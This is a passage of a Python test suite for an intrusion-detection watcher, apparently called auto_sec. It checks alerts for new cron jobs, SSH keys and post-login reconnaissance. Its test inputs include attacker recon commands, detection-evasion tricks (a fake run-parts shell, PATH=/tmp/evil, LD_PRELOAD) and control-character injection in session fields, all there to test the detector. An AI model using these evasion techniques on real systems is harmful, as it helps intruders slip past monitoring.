        self.ran(5050, 5049, "/usr/bin/sleep", ["sleep", "60"], cgroup="/user.slice/user-0.slice/session-7.scope")
        three = self.change(3)
        # the program that runs on does not keep the login alive
        self.assertEqual(self.both(), ([three], [one, two]))
        self.assertEqual(self.quiet(), [one, two])
        # a watcher that starts and finds only such a session never takes it for a login
        self.restart()
        self.ran(5051, 5049, "/usr/bin/sleep", ["sleep", "60"], cgroup="/user.slice/user-0.slice/session-7.scope")
        four = self.change(4)
        self.assertEqual(self.look(), [four])

    def test_an_auto_sec_run_on_detection(self):
        """while an auto_sec run works on detection (its mark is younger than 15 minutes) changes are written down, and told when it is over"""
        t = self.lab.clock.t
        mark = self.lab.write("/run/auto-sec/detect-planned", "", mtime=t)
        one = self.change(1)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.quiet(), [one])
        self.assertEqual(self.look(800), [])               # 14 minutes and 20 seconds: the run may still be at work
        self.assertEqual(self.both(), ([], [one]))         # 15:20
        self.assertEqual(self.note["text"].split("\n")[-2], self.span(t + 60, t + 60))
        # the next run; the alert for what changes after it comes first, then the note
        os.utime(mark, (self.lab.clock.t, self.lab.clock.t))
        two = self.change(2)
        self.assertEqual(self.look(), [])
        os.utime(mark, (self.lab.clock.t - 901, self.lab.clock.t - 901))
        three = self.change(3)
        self.assertEqual(self.both(), ([three], [two]))

    def test_the_first_fifteen_minutes(self):
        """the watcher's very first 15 minutes on a server: the run that installs it is still at work, changes are written down and told afterwards"""
        lab = Lab()
        self.addCleanup(lab.close)
        lab.write("/etc/passwd", PASSWD)
        lab.write("/etc/crontab", "# crontab\n")
        w = mod.Watcher(mod.load_conf(), now=lab.clock)
        w.start()
        lab.texts()
        w.places.check_now()
        lab.clock.t += 600
        lab.write("/etc/cron.d/installed-by-the-run", "# x\n")
        w.places.check_now()
        self.assertEqual(lab.notices(), [])
        self.assertEqual(len(w.status()["quiet_changes"]), 1)
        w.stop()
        self.assertEqual(lab.notices(), [])
        w = mod.Watcher(mod.load_conf(), now=lab.clock)            # the run restarts it: still the first 15 minutes
        w.start()
        lab.clock.t += 290
        lab.write("/etc/cron.d/second", "# x\n")
        w.places.check_now()
        self.assertEqual(lab.notices(), [])
        lab.clock.t += 20
        lab.write("/etc/cron.d/third", "# x\n")
        w.places.check_now()
        got = lab.notices()
        self.assertEqual([n["tag"] for n in got], ["place", "info"])
        self.assertEqual(got[0]["text"].split("\n")[1:-2], ["- A new scheduled job: /etc/cron.d/third"])
        self.assertEqual(got[1]["text"].split("\n")[1:], [
            "- A new scheduled job: /etc/cron.d/installed-by-the-run",
            "- A new scheduled job: /etc/cron.d/second",
            "from %s to %s" % (mod.both_times(T0 + 600), mod.both_times(T0 + 890)),
            self.TOLD_LAST])
        self.assertEqual(w.status()["counts"]["places_told"], 2)
        # a first 15 minutes in which nothing changed: no note
        lab.clock.t += 60
        w.places.check_now()
        self.assertEqual(lab.notices(), [])
        self.assertEqual((w.count["errors"], w.places.count["errors"]), (0, 0))
        mod.ROOT = detect.ROOT = self.lab.root

    def test_the_first_minute_in_test_mode(self):
        """test_mode = true (auto_sec's own live test): the quiet time after the very first start is 60 seconds, not 15 minutes"""
        lab = Lab("learning_days = 7\ntest_mode = true\n")
        self.addCleanup(lab.close)
        lab.write("/etc/passwd", PASSWD)
        lab.write("/etc/crontab", "# crontab\n")
        w = mod.Watcher(mod.load_conf(), now=lab.clock)
        w.start()
        lab.texts()
        w.places.check_now()
        self.assertEqual((w.places.first_quiet, self.w.places.first_quiet), (60, 900))
        self.assertEqual((mod.FIRST_QUIET_TEST, mod.FIRST_QUIET), (60, 900))
        lab.clock.t += 59
        lab.write("/etc/cron.d/first", "# x\n")
        w.places.check_now()
        self.assertEqual(lab.notices(), [])
        self.assertEqual(len(w.status()["quiet_changes"]), 1)
        lab.clock.t += 1
        lab.write("/etc/cron.d/second", "# x\n")
        w.places.check_now()
        got = lab.notices()
        self.assertEqual([n["tag"] for n in got], ["place", "info"])
        self.assertEqual(got[0]["text"].split("\n")[1:-2], ["- A new scheduled job: /etc/cron.d/second"])
        self.assertEqual(got[1]["text"].split("\n")[1:-2], ["- A new scheduled job: /etc/cron.d/first"])
        self.assertEqual((w.count["errors"], w.places.count["errors"]), (0, 0))
        mod.ROOT = detect.ROOT = self.lab.root

    # ---- 0.9: a key that auto_sec's own buttons put back
    HEAD_BUTTONS = ("Watched places changed while auto_sec itself was at work (a run, a quiet login, the first 15 minutes "
                    "after the watcher was installed, or one of its buttons):")
    LAST_BUTTONS = "Nothing to do if that was your auto_sec run, or your own \"undo\" of a button. If it was neither, look at the server now."

    def changed(self, what, fp, path, ago=0):
        """One line of /var/lib/auto-sec/act/changed, as auto-sec-act writes it before it changes a key file."""
        t = self.lab.clock.t - ago
        full = self.lab.path("/var/lib/auto-sec/act/changed")
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full, "a", encoding="ascii") as fh:
            fh.write("%s %d %s SHA256:%s %s\n" % (mod.stamp(t), t, what, fp, path))

    def test_a_key_that_undo_puts_back_is_told_in_the_note_not_as_an_alert(self):
        """0.9: `auto-sec-act undo` puts a locked key back: no break-in alert, one line in the note about auto_sec's own changes"""
        rsa, rsa_fp = made_key("ssh-rsa", 7, "deploy@laptop")
        self.lab.write("/root/.ssh/authorized_keys", KEY + "\n" + rsa + "\n")
        self.assertEqual(len(self.look()), 1)
        # the button locks the key: the line becomes a comment. A key that goes away sends nothing.
        self.changed("lock", rsa_fp, "/root/.ssh/authorized_keys")
        self.lab.write("/root/.ssh/authorized_keys", KEY + "\n# auto_sec locked this key (x, button 0123abcd): " + rsa + "\n")
        self.assertEqual(self.look(), [])
        # undo: the line is back. auto-sec-act said so first, with the key's fingerprint.
        self.lab.clock.t += 600
        self.changed("undo", rsa_fp, "/root/.ssh/authorized_keys", ago=-20)        # (20 s before the look that sees it)
        self.lab.write("/root/.ssh/authorized_keys", KEY + "\n" + rsa + "\n")
        t = self.lab.clock.t + 60
        self.lab.clock.t = t
        self.w.places.check_now()
        got = self.lab.notices()
        self.assertEqual([n["tag"] for n in got], ["info"])
        line = "auto_sec's buttons put a key back (undo): root can log in again with RSA SHA256:%s in /root/.ssh/authorized_keys" % rsa_fp
        self.assertEqual(got[0]["text"].split("\n"), [self.HEAD_BUTTONS, "- " + line, self.span(t, t), self.LAST_BUTTONS])
        self.assertEqual([k for k in got[0] if k in ("act", "unit", "user", "fp", "ses", "app")], [])
        self.assertEqual(self.quiet(), [line])                                     # and it is in the list for the plan
        counts = self.w.status()["counts"]
        self.assertEqual((counts["places_quiet"], counts["places_told"], counts["places_said"]), (1, 1, 1))
        self.assertEqual(self.look(), [])                                          # said once

    def test_only_the_key_that_undo_named_and_only_for_five_minutes(self):
        """0.9: another key in the same file in the same minutes is an alert; so is the same key 6 minutes later, a key after a "lock" line, and a key in another file"""
        rsa, rsa_fp = made_key("ssh-rsa", 7)
        ed2, ed2_fp = made_key("ssh-ed25519", 10, "not the owner's")
        root, deploy = "/root/.ssh/authorized_keys", "/home/deploy/.ssh/authorized_keys"
        # undo puts rsa back, and somebody adds a key of their own to the same file at the same time
        self.changed("undo", rsa_fp, root)
        self.lab.write(root, KEY + "\n" + rsa + "\n" + ed2 + "\n")
        self.lab.clock.t += 60
        self.w.places.check_now()
        got = self.lab.notices()
        self.assertEqual([n["tag"] for n in got], ["place", "info"])
        self.assertEqual(got[0]["text"].split("\n")[1:-2], [
            "- A new SSH key can log in as root: ED25519 SHA256:%s (comment: not the owner's) in %s" % (ed2_fp, root)])
        self.assertEqual((got[0]["act"], got[0]["user"], got[0]["fp"]), ("lock_key", "root", "SHA256:" + ed2_fp))
        self.assertEqual((got[1]["text"].split("\n")[0], got[1]["text"].split("\n")[-1]), (self.HEAD_BUTTONS, self.LAST_BUTTONS))
        self.assertIn("put a key back (undo): root can log in again with RSA SHA256:%s" % rsa_fp, got[1]["text"])
        # the same key, taken out and put in again 6 minutes after the undo: an alert like any other
        self.lab.write(root, KEY + "\n" + ed2 + "\n")
        self.assertEqual(self.look(), [])
        self.lab.clock.t += 300
        self.lab.write(root, KEY + "\n" + ed2 + "\n" + rsa + "\n")
        self.assertEqual(self.look(), ["A new SSH key can log in as root: RSA SHA256:%s (comment: none) in %s" % (rsa_fp, root)])
        # a "lock" line gives a key no cover: who puts a locked key back by hand is an alert
        self.lab.write(root, KEY + "\n" + ed2 + "\n")
        self.assertEqual(self.look(), [])
        self.changed("lock", rsa_fp, root)
        self.lab.write(root, KEY + "\n" + ed2 + "\n" + rsa + "\n")
        self.assertEqual(len(self.look()), 1)
        # an undo for one file says nothing about another file, or about another account
        self.changed("undo", rsa_fp, root)
        self.lab.write(deploy, rsa + "\n")
        self.assertEqual(self.look(), ["A new SSH key can log in as deploy: RSA SHA256:%s (comment: none) in %s" % (rsa_fp, deploy)])
        # lines that are no lines of auto-sec-act are not read as one, and a file that is not there is no error
        with open(self.lab.path("/var/lib/auto-sec/act/changed"), "a", encoding="utf-8") as fh:
            fh.write("junk\n\n%d undo SHA256:%s %s\nundo\n" % (self.lab.clock.t + 60, ed2_fp, deploy) + "x" * 70000 + "\n")
        self.lab.write(deploy, rsa + "\n" + ed2 + "\n")
        self.assertEqual(len(self.look()), 1)
        os.unlink(self.lab.path("/var/lib/auto-sec/act/changed"))
        self.assertEqual(self.w.places.by_buttons(self.lab.clock.t), {})
        self.assertEqual(self.look(), [])


class TestRecon(WithWatcher):
    PERSON = (("/usr/bin/id", ["id"]), ("/usr/bin/uname", ["uname", "-a"]), ("/usr/bin/ps", ["ps", "aux"]),
              ("/usr/bin/ss", ["ss", "-tulpn"]), ("/usr/bin/find", ["find", "/", "-perm", "-4000"]),
              ("/usr/bin/cat", ["cat", "/etc/passwd"]), ("/usr/bin/whoami", ["whoami"]), ("/usr/bin/last", ["last"]),
              ("/usr/bin/df", ["df", "-h"]))
    TEXT = "Someone who just got in often does this first. If this login was you, all is well."

    def setUp(self):
        super().setUp()
        self.lab.clock.t += 100                            # the logins of these tests begin after the watcher started
        self.t = self.lab.clock.t

    def login(self, n=7, leader=4999, mark="l", start=None, **more):
        """A login session: logind's file, the sender's marker, sshd's process and the person's shell."""
        start = self.lab.clock.t if start is None else start
        self.lab.session(n, leader, start, **more)
        if mark:
            self.lab.marker(leader, mark, start)
        cgroup = "/user.slice/user-0.slice/session-%s.scope" % n
        self.lab.proc(leader, cgroup=cgroup, exe="/usr/sbin/sshd", argv=["sshd: root@pts/0"], ppid=900)
        self.ran(leader + 1, leader, "/usr/bin/bash", ["-bash"], cgroup=cgroup)
        return cgroup

    def typed(self, cmds, n=7, leader=4999, first=6000, gap=5):
        """The person types these commands, one every few seconds."""
        for i, (prog, argv) in enumerate(cmds):
            self.ran(first + i, leader + 1, prog, argv, cgroup="/user.slice/user-0.slice/session-%s.scope" % n)
            if i < len(cmds) - 1:
                self.tick(gap)

    def test_a_login_looks_around(self):
        """8 inspection commands of 5 kinds within a minute, 2 of them "who am I": one message; 7 are not enough"""
        self.login()
        self.typed(self.PERSON[:7])
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        self.typed(self.PERSON[7:8], first=6100)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["tag"], "recon")
        self.assertEqual(got[0]["text"].split("\n"), [
            "The SSH login of root from 203.0.113.5 is looking around:",
            "8 inspection commands in 33 seconds (id, uname, ps, ss, find, ...)",
            "time: " + mod.both_times(self.t),
            self.TEXT])
        self.assertEqual(got[0]["short"], time.strftime("%H:%M UTC", time.gmtime(self.t + 33)) + " root from 203.0.113.5 is looking around")
        self.assertEqual(got[0]["ts"], "%d" % (self.t + 33))
        self.assertEqual(self.w.status()["counts"]["logins_said"], 1)

    def test_the_threshold(self):
        """not an alert: 8 without a "who am I", 8 of 4 kinds, 8 in more than a minute, 4 each in two logins"""
        self.login()
        self.typed([("/usr/bin/" + name, [name]) for name in ("ps", "ss", "df", "free", "uptime", "mount", "lsblk", "top", "id")])
        self.tick(61)                                      # one "who am I" only
        self.typed([("/usr/bin/" + name, [name]) for name in ("id", "id", "id", "uname", "uname", "ps", "ps", "ss", "ss")], first=6100)
        self.tick(61)                                      # four kinds only
        self.typed(self.PERSON[:8], first=6200, gap=9)     # 63 seconds
        self.tick(61)
        self.login(8, 5100)
        self.typed(self.PERSON[:4], first=6300)
        self.typed(self.PERSON[4:8], n=8, leader=5100, first=6400)
        self.ticks(15)
        self.assertEqual(self.lab.notices(), [])

    def test_a_quiet_login_is_exempt(self):
        """the sender's marker says quiet: nothing is said, however much the login looks around"""
        self.login(mark="q")
        self.typed(self.PERSON * 3)
        self.ticks(15)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.w.recon.count["quiet"], 1)   # asked once, not for every command

    def test_a_quiet_login_is_exempt_for_its_whole_life(self):
        """the one hour of the places check does not count here: a quiet login may look around a day later too"""
        self.login(mark="q")
        self.assertTrue(self.w.sessions.quiet_lately())
        self.tick(86400)
        self.assertFalse(self.w.sessions.quiet_lately())   # for the places check this login is over
        self.typed(self.PERSON * 3)
        self.ticks(15)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.w.recon.count, {"greeting": 0, "quiet": 1, "old": 0, "said": 0})

    def test_a_marker_of_another_login(self):
        """a marker whose time is not this session's start belongs to another login: this one is not quiet (session file with and without its start time)"""
        self.login(7, 4999, mark="")
        self.lab.marker(4999, "q", self.t - 5000)
        self.login(8, 5100, mark="", realtime=False)
        self.lab.marker(5100, "q", self.t - 5000)
        self.typed(self.PERSON[:8], gap=1)
        self.typed(self.PERSON[:8], n=8, leader=5100, first=6100, gap=1)
        self.ticks(2)
        self.assertEqual(self.lab.notices(), [])           # for 10 s the watcher waits for the sender's word
        self.ticks(10)
        got = self.lab.notices()
        self.assertEqual([n["tag"] for n in got], ["recon", "recon"])
        self.assertEqual(self.w.recon.count, {"greeting": 0, "quiet": 0, "old": 0, "said": 2})
        # the marker of this very login: quiet, also when the session file has no start time
        self.login(9, 5200, mark="q", realtime=False)
        self.typed(self.PERSON[:8], n=9, leader=5200, first=6200, gap=1)
        self.ticks(15)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.w.recon.count["quiet"], 1)

    def test_once_for_a_session_and_again_after_an_hour(self):
        """once per session; the same session again at the earliest after one hour"""
        self.login()
        self.typed(self.PERSON * 4)
        self.ticks(120)
        self.assertEqual(len(self.lab.notices()), 1)
        self.lab.clock.t = self.t + 3500
        self.typed(self.PERSON, first=6100)
        self.assertEqual(self.lab.notices(), [])
        self.lab.clock.t = self.t + 3800
        self.typed(self.PERSON, first=6200)
        self.assertEqual(len(self.lab.notices()), 1)

    def test_the_sender_has_not_decided_yet(self):
        """no marker yet: the watcher looks again every second, for 10 seconds"""
        self.login(mark="")
        self.typed(self.PERSON[:8], gap=1)
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        self.lab.marker(4999, "l", self.t)
        self.tick(1)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[1], "8 inspection commands in 7 seconds (id, uname, ps, ss, find, ...)")
        # the same, and the marker says quiet
        self.login(8, 5100, mark="")
        self.typed(self.PERSON[:8], n=8, leader=5100, first=6100, gap=1)
        self.ticks(3)
        self.lab.marker(5100, "q", self.lab.clock.t - 10)
        self.ticks(15)
        self.assertEqual(self.lab.notices(), [])

    def test_no_marker_at_all(self):
        """the sender never says anything: said after 10 seconds for a login that began after the watcher started, never for an older one"""
        self.login(mark="")
        self.typed(self.PERSON[:8], gap=1)
        self.ticks(9)
        self.assertEqual(self.lab.notices(), [])
        self.tick(1)
        self.assertEqual(len(self.lab.notices()), 1)
        # a login that is older than the watcher: by the session file's REALTIME, or by the file's own time
        self.login(8, 5100, mark="", start=T0 - 500)
        self.login(9, 5200, mark="", start=T0 - 500, realtime=False)
        self.typed(self.PERSON[:8], n=8, leader=5100, first=6100, gap=1)
        self.typed(self.PERSON[:8], n=9, leader=5200, first=6200, gap=1)
        self.ticks(20)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.w.recon.count["old"], 2)
        # a session file that is gone before anybody could read it: nothing is known, nothing is said
        cgroup = "/user.slice/user-0.slice/session-10.scope"
        self.lab.proc(5300, cgroup=cgroup, exe="/usr/bin/bash", ppid=900)
        self.typed(self.PERSON[:8], n=10, leader=5299, first=6300, gap=1)
        self.ticks(20)
        self.assertEqual(self.lab.notices(), [])

    def test_the_greeting_of_a_login_is_not_the_person(self):
        """PAM's greeting runs uname three times, find, who, id and more through run-parts in the new session: not counted"""
        cgroup = self.login()
        motd = "/usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new"
        self.ran(5011, 4999, "/usr/bin/dash", ["sh", "-c", motd], cgroup=cgroup)
        self.ran(5014, 5011, "/usr/bin/env", ["/usr/bin/env", "-i", "PATH=/usr/bin", "run-parts", "--lsbsysinit", "/etc/update-motd.d"], cgroup=cgroup)
        self.lab.proc(5014, exe="/usr/bin/run-parts", argv=["run-parts", "--lsbsysinit", "/etc/update-motd.d"],
                      environ=["PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"])
        for ev in (("open", 5014, "/usr/bin/run-parts"), ("open", 5014, LD), ("exec", 5014)):     # the same process goes on as run-parts
            self.w.feed(ev)

        def script(pid, name, argv, parent=5014):
            self.ran(pid, parent, name, argv, cgroup=cgroup, opens=[name, "/usr/bin/dash", LD], exe="/usr/bin/dash")

        script(5018, "/etc/update-motd.d/00-header", ["/bin/sh", "/etc/update-motd.d/00-header"])
        self.ran(5019, 5018, "/usr/bin/uname", ["uname", "-o"], cgroup=cgroup)
        self.ran(5020, 5018, "/usr/bin/uname", ["uname", "-r"], cgroup=cgroup)
        self.ran(5021, 5018, "/usr/bin/uname", ["uname", "-m"], cgroup=cgroup)
        script(5024, "/usr/share/landscape/landscape-sysinfo.wrapper", ["/bin/sh", "/etc/update-motd.d/50-landscape-sysinfo"])
        self.ran(5052, 5024, "/usr/bin/find", ["find", "/var/lib/landscape/landscape-sysinfo.cache", "-newermt", "now-1 minutes"], cgroup=cgroup)
        self.ran(5056, 5024, "/usr/bin/cut", ["cut", "-f1", "-d", " ", "/proc/loadavg"], cgroup=cgroup)
        self.ran(5059, 5024, "/usr/bin/date", ["/bin/date"], cgroup=cgroup)
        self.ran(5060, 5024, "/usr/bin/landscape-sysinfo", ["/usr/bin/python3", "/usr/bin/landscape-sysinfo"], cgroup=cgroup,
                 opens=["/usr/bin/landscape-sysinfo", "/usr/bin/python3.12", LD], exe="/usr/bin/python3.12")
        self.ran(5062, 5060, "/usr/bin/who", ["who", "-q"], cgroup=cgroup)
        script(5070, "/etc/update-motd.d/91-release-upgrade", ["/bin/sh", "/etc/update-motd.d/91-release-upgrade"])
        self.ran(5074, 5070, "/usr/bin/id", ["id", "-u"], cgroup=cgroup)
        script(5085, "/etc/update-motd.d/98-fsck-at-reboot", ["/bin/sh", "/etc/update-motd.d/98-fsck-at-reboot"])
        self.ran(5092, 5085, "/usr/bin/mount", ["mount"], cgroup=cgroup)
        self.ran(5139, 5070, "/usr/bin/dpkg", ["/usr/bin/dpkg", "--print-foreign-architectures"], cgroup=cgroup)
        self.ticks(15)
        self.assertEqual(self.lab.notices(), [])           # 8 inspection commands of 6 kinds: all the greeting's
        self.assertEqual(self.w.recon.count["greeting"], 8)
        self.assertEqual(self.w.recon.cmds, {})
        # what the person types after that counts from zero
        self.typed(self.PERSON[:7])
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        self.typed(self.PERSON[7:8], first=6100)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[1], "8 inspection commands in 33 seconds (id, uname, ps, ss, find, ...)")
        # a watcher that started in the middle of a greeting knows run-parts from /proc
        self.restart()
        self.login(8, 5500, mark="l")
        self.lab.proc(5514, cgroup="/user.slice/user-0.slice/session-8.scope", exe="/usr/bin/run-parts", ppid=5500,
                      argv=["run-parts", "--lsbsysinit", "/etc/update-motd.d"], environ=["PATH=/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin"])
        self.lab.proc(5518, cgroup="/user.slice/user-0.slice/session-8.scope", exe="/usr/bin/dash", ppid=5514)
        for n in range(10):
            self.ran(5600 + n, 5518, "/usr/bin/uname", ["uname", "-a"], cgroup="/user.slice/user-0.slice/session-8.scope")
            self.ran(5700 + n, 5518, "/usr/bin/id", ["id"], cgroup="/user.slice/user-0.slice/session-8.scope")
        self.assertEqual(self.w.recon.count["greeting"], 20)
        # asked once for each process on the way up, not for every command
        self.assertEqual(self.w.tracker.facts, {5518: False, 5514: True})

    def greeted(self, n, runner, exe="/usr/bin/run-parts", argv=("run-parts", "--lsbsysinit", "/etc/update-motd.d"),
                environ=("PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",), opens=None, leader=None):
        """A login, and below its shell a process that says it is the greeting; under it the person's commands.
        Returns how many notices came."""
        leader = leader or 7000 + 100 * n
        cgroup = self.login(n, leader)
        if exe is not None:
            self.lab.proc(runner, cgroup=cgroup, exe=exe, argv=list(argv), ppid=leader + 1,
                          environ=None if environ is None else list(environ))
        if opens:                                          # the watcher saw it start (else it knows it from /proc alone)
            for ev in [("fork", leader + 1, runner)] + [("open", runner, name) for name in opens] + [("exec", runner)]:
                self.w.feed(ev)
        for i, (prog, argv) in enumerate(self.PERSON[:8]):
            self.ran(runner + 10 + i, runner, prog, argv, cgroup=cgroup)
            self.tick(1)
        return len(self.lab.notices())

    def test_what_only_looks_like_the_greeting(self):
        """a copy of sh called run-parts, run-parts on a folder of one's own, a greeting script started by hand with another PATH: all counted"""
        # the real one, for comparison: PAM's run-parts, seen from /proc alone and seen by its start
        self.assertEqual(self.greeted(1, 7150), 0)
        self.assertEqual(self.greeted(2, 7250, opens=["/usr/bin/run-parts", LD]), 0)
        self.assertEqual(self.w.recon.count["greeting"], 16)
        # 1. cp /bin/sh /tmp/run-parts; /tmp/run-parts -c 'id; whoami; ...'
        self.assertEqual(self.greeted(3, 7350, exe="/tmp/run-parts", argv=("/tmp/run-parts", "-c", "id; whoami")), 1)
        #    ... also when it calls itself exactly like PAM's
        self.assertEqual(self.greeted(4, 7450, exe="/tmp/run-parts"), 1)
        self.assertEqual(self.greeted(5, 7550, exe="/home/deploy/run-parts", opens=["/home/deploy/run-parts"]), 1)
        # 2. run-parts /tmp/d, with a script of one's own in /tmp/d
        self.assertEqual(self.greeted(6, 7650, argv=("run-parts", "/tmp/d")), 1)
        self.assertEqual(self.greeted(7, 7750, argv=("run-parts", "--lsbsysinit", "/etc/update-motd.d", "/tmp/d")), 1)
        self.assertEqual(self.greeted(8, 7850, argv=("run-parts", "--lsbsysinit", "/etc/update-motd.d/../../tmp/d")), 1)
        # 3. the real command with another environment: PATH=/tmp/evil runs the intruder's own uname
        for n, environ in enumerate((
                ("PATH=/tmp/evil:/usr/bin",), ("PATH=/usr/bin:/home/deploy/bin",), ("PATH=/usr/bin:",), ("PATH=",), ("PATH=/usr/../tmp",),
                ("PATH=/usr/bin", "LD_PRELOAD=/tmp/x.so"), ("PATH=/usr/bin", "HOME=/root"), ("LD_PRELOAD=/tmp/x.so",), (), ("PATH=bin",),
                ("PATH=/usr/bin\n",), ("PATH=/usr/./bin",), ("PATH=/usrx/bin",), ("PATH=/snap/bin/x",), ("XPATH=/usr/bin",)), 9):
            self.assertEqual(self.greeted(n, 7050 + 100 * n, environ=environ), 1, environ)
        # 4. what cannot be asked is not the greeting: its environment cannot be read; the process is gone
        self.assertEqual(self.greeted(30, 10050, environ=None), 1)
        self.assertEqual(self.greeted(31, 10150, exe=None), 1)
        # 5. the tracker saw it start another program than /proc now shows
        self.assertEqual(self.greeted(32, 10250, opens=["/tmp/evil"]), 1)
        self.assertEqual(self.w.recon.count["greeting"], 16)
        # 6. an answer holds only until the process starts another program: a shell that was asked (no), then
        #    becomes PAM's run-parts in the same process (as `env` does), is asked again
        cgroup = self.login(33, 10300)
        self.lab.proc(10350, cgroup=cgroup, exe="/usr/bin/dash", argv=["sh"], ppid=10301)
        for i, (prog, argv) in enumerate(self.PERSON[:3]):
            self.ran(10360 + i, 10350, prog, argv, cgroup=cgroup)
        self.assertEqual(self.w.tracker.facts[10350], False)
        self.lab.proc(10350, exe="/usr/bin/run-parts", argv=["run-parts", "--lsbsysinit", "/etc/update-motd.d"], environ=["PATH=/usr/bin:/bin"])
        for ev in (("open", 10350, "/usr/bin/run-parts"), ("open", 10350, LD), ("exec", 10350)):
            self.w.feed(ev)
        for i, (prog, argv) in enumerate(self.PERSON[:8]):
            self.ran(10370 + i, 10350, prog, argv, cgroup=cgroup)
            self.tick(1)
        self.assertEqual((self.lab.notices(), self.w.tracker.facts[10350], self.w.recon.count["greeting"]), ([], True, 24))
        # 7. a shell behind run-parts' name: a failed exec of run-parts, then sh with run-parts' command line, and /proc
        #    made to look right (a process can forge its exe link). The watcher saw it start: it is the shell.
        self.assertEqual(self.greeted(34, 10450, opens=["/usr/bin/run-parts", "/usr/bin/dash", LD]), 1)
        self.assertEqual(self.w.tracker.prog_of(10450), "/usr/bin/dash")
        # 8. a program of one's own, and a failed exec of run-parts in the same moment: the name is run-parts then,
        #    but run-parts was not the one and only file of that start
        self.assertEqual(self.greeted(35, 10550, opens=["/home/deploy/evil", "/usr/bin/run-parts"]), 1)
        self.assertEqual(self.w.tracker.prog_of(10550), "/usr/bin/run-parts")
        self.assertEqual(self.w.recon.count["greeting"], 24)
        # the system's own PATH folders, as PAM and Ubuntu's /etc/environment write them
        for path in ("/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin", "/bin"):
            self.assertTrue(all(mod.SYSTEM_PATH.fullmatch(f) for f in path.split(":")), path)

    def test_a_greeting_script_is_not_exempt_by_its_place(self):
        """a file under /etc/update-motd.d that somebody starts by hand is not the greeting: what it runs counts"""
        cgroup = self.login()
        self.ran(5018, 5000, "/etc/update-motd.d/00-header", ["/bin/sh", "/etc/update-motd.d/00-header"], cgroup=cgroup,
                 opens=["/etc/update-motd.d/00-header", "/usr/bin/dash", LD], exe="/usr/bin/dash")
        for i, (prog, argv) in enumerate(self.PERSON[:8]):
            self.ran(5100 + i, 5018, prog, argv, cgroup=cgroup)
            self.tick(1)
        self.assertEqual(len(self.lab.notices()), 1)
        self.assertEqual(self.w.recon.count["greeting"], 0)

    def test_who_is_looking_around(self):
        """the console login of an account; a login over another door; odd values in the session file are made harmless"""
        self.login(7, 4999, rhost="", service="login")
        self.typed(self.PERSON[:8], gap=1)
        got = self.lab.notices()
        self.assertEqual(got[0]["text"].split("\n")[0], "The console login of root is looking around:")
        self.assertTrue(got[0]["short"].endswith(" root on the console is looking around"))
        self.login(8, 5100, user="deploy", rhost="198.51.100.7", service="cockpit")
        self.typed(self.PERSON[:8], n=8, leader=5100, first=6100, gap=1)
        self.assertEqual(self.lab.texts()[0].split("\n")[0], "The login of deploy from 198.51.100.7 is looking around:")
        self.login(9, 5200, user="ro\x1bot{{x}}", rhost="evil host\x07 name\nsecond line")
        self.typed(self.PERSON[:8], n=9, leader=5200, first=6200, gap=1)
        text = self.lab.texts()[0]
        self.assertEqual(text.split("\n")[0], "The SSH login of ro?ot{{x}} from evil host? name is looking around:")
        self.assertEqual(len(text.split("\n")), 4)
        # a session whose number begins with c (a system without the kernel's audit numbers)
        self.login("c2", 5300)
        self.typed(self.PERSON[:8], n="c2", leader=5300, first=6300, gap=1)
        self.assertEqual(len(self.lab.notices()), 1)
        # su and sudo stay in the session: what is typed after them counts for the same login
        self.login(11, 5400)
        self.typed(self.PERSON[:4], n=11, leader=5400, first=6400, gap=1)
        self.ran(5450, 5401, "/usr/bin/sudo", ["sudo", "-i"], cgroup="/user.slice/user-0.slice/session-11.scope")
        self.ran(5451, 5450, "/usr/bin/bash", ["-bash"], cgroup="/user.slice/user-0.slice/session-11.scope")
        for i, (prog, argv) in enumerate(self.PERSON[4:7]):
            self.ran(5460 + i, 5451, prog, argv, cgroup="/user.slice/user-0.slice/session-11.scope")
        self.assertEqual(self.lab.texts()[0].split("\n")[1], "8 inspection commands in 3 seconds (id, uname, ps, ss, sudo, ...)")

    def test_not_during_an_auto_sec_run_on_detection(self):
        """while an auto_sec run works on detection, a login that looks around is not said"""
        self.lab.write("/run/auto-sec/detect-planned", "", mtime=self.lab.clock.t)
        self.login()
        self.typed(self.PERSON, gap=1)
        self.ticks(15)
        self.assertEqual(self.lab.notices(), [])

    def test_switched_off(self):
        """recon = false: no alert 3, status says why, and the note of the first start does not promise it"""
        self.lab.write("/etc/auto-sec/breakin.conf", "[breakin]\nrecon = false\n")
        os.unlink(self.lab.state + "/known.json")          # a very first start with this setting
        self.w = self.watcher()
        first = self.lab.texts()
        self.assertEqual(len(first), 1)
        self.assertIn("for changes in the places intruders use to come back.\nAfter that", first[0])
        self.assertNotIn("looks around", first[0])
        self.assertIsNone(self.w.recon)
        self.login()
        self.typed(self.PERSON * 2, gap=1)
        self.ticks(15)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.w.status()["recon"], "off (the setting)")

    def test_a_server_without_logind(self):
        """no /run/systemd/sessions on the server: alert 3 is off, status says so, and nothing else stops"""
        self.assertEqual(self.w.status()["recon"], "on")
        os.rmdir(self.lab.path("/run/systemd/sessions"))
        self.restart()
        self.assertEqual(self.w.status()["recon"], "off (this server has no /run/systemd/sessions: no systemd-logind)")
        self.assertEqual(self.w.status()["problems"], [])
